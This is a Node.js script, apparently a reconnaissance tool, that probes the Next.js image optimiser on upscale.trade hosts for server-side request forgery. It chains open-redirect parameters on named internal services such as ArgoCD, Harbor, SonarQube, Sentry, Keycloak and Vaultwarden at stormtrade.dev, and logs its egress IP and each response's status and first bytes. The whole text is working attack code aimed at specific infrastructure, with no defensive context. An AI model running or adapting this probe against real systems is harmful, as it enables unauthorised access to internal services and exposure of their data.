const crypto=require('crypto');
const sha=b=>crypto.createHash('sha256').update(b).digest('hex');
const IMG='https://app.upscale.trade/favicon.ico'; // allowed-host image control
const LAND='https://upscale.trade', FEED='https://feeds.upscale.trade';
const opt=(base,t)=>`${base}/_next/image;.png?url=${encodeURIComponent(t)}&w=64&q=75`;
const C=encodeURIComponent(IMG);
const tests=[
 ['land_control_appico',opt(LAND,IMG)],
 ['feed_control_appico',opt(FEED,IMG)],
 ['feed_sentry_ico',opt(FEED,'https://sentry.stormtrade.dev/favicon.ico')],
 ['feed_self_ico',opt(FEED,'https://feeds.upscale.trade/favicon.ico')],
 ['argo_return_ico',opt(LAND,'https://argocd.k8s.stormtrade.dev/login?return_url='+C)],
 ['argo_login_ico',opt(LAND,'https://argocd.k8s.stormtrade.dev/login?redirect='+C)],
 ['harbor_redirect_ico',opt(LAND,'https://harbor.stormtrade.dev/c/login?redirect_url='+C)],
 ['harbor_logout_ico',opt(LAND,'https://harbor.stormtrade.dev/c/log_out?redirect_url='+C)],
 ['sonar_logout_ico',opt(LAND,'https://sonarqube.k8s.stormtrade.dev/sessions/logout?redirect='+C)],
 ['sonar_api_logout_ico',opt(LAND,'https://sonarqube.k8s.stormtrade.dev/api/authentication/logout?redirect='+C)],
 ['sentry_next_ico',opt(LAND,'https://sentry.stormtrade.dev/login/sentry/?next='+C)],
 ['sentry_auth_ico',opt(LAND,'https://sentry.stormtrade.dev/auth/login/sentry/?next='+C)],
 ['tolgee_redirect_ico',opt(LAND,'https://translate.upscale.trade/login?redirect='+C)],
 ['tolgee_finalurl_ico',opt(LAND,'https://translate.upscale.trade/login?finalUrl='+C)],
 ['posthog_next_ico',opt(LAND,'https://posthog.stormtrade.dev/login?next='+C)],
 ['docs_redirect_ico',opt(LAND,'https://docs.upscale.trade/login?redirect='+C)],
 ['feeds_redirect_ico',opt(LAND,'https://feeds.upscale.trade/?redirect='+C)],
 ['feeds_login_ico',opt(LAND,'https://feeds.upscale.trade/login?redirect='+C)],
 ['landing_redirect_ico',opt(LAND,'https://landing.stormtrade.dev/?redirect='+C)],
 ['grafana_login_ico',opt(LAND,'https://grafana.k8s.stormtrade.dev/login?redirect='+C)],
 ['kc_postlogout_ico',opt(LAND,'https://auth.stormtrade.dev/auth/realms/storm/protocol/openid-connect/logout?post_logout_redirect_uri='+C+'&client_id=netbird-client')],
 ['vault_endsession_ico',opt(LAND,'https://vault.stormtrade.dev/identity/connect/endsession?post_logout_redirect_uri='+C+'&client_id=vaultwarden')],
];
(async()=>{
 console.log('EGRESS',(await (await fetch('https://ifconfig.me')).text()).trim());
 for(const [tag,u] of tests){
  try{
   const r=await fetch(u,{headers:{'user-agent':'Mozilla/5.0'},redirect:'follow'});
   const b=Buffer.from(await r.arrayBuffer());
   console.log('T',tag,'STATUS',r.status,'CT',r.headers.get('content-type'),'LEN',b.length,'SHA',sha(b).slice(0,16),'P',b.slice(0,80).toString('utf8').replace(/\n/g,' '));
  }catch(e){console.log('T',tag,'ERR',String(e).slice(0,120));}
  await new Promise(r=>setTimeout(r,1500));
 }
})();
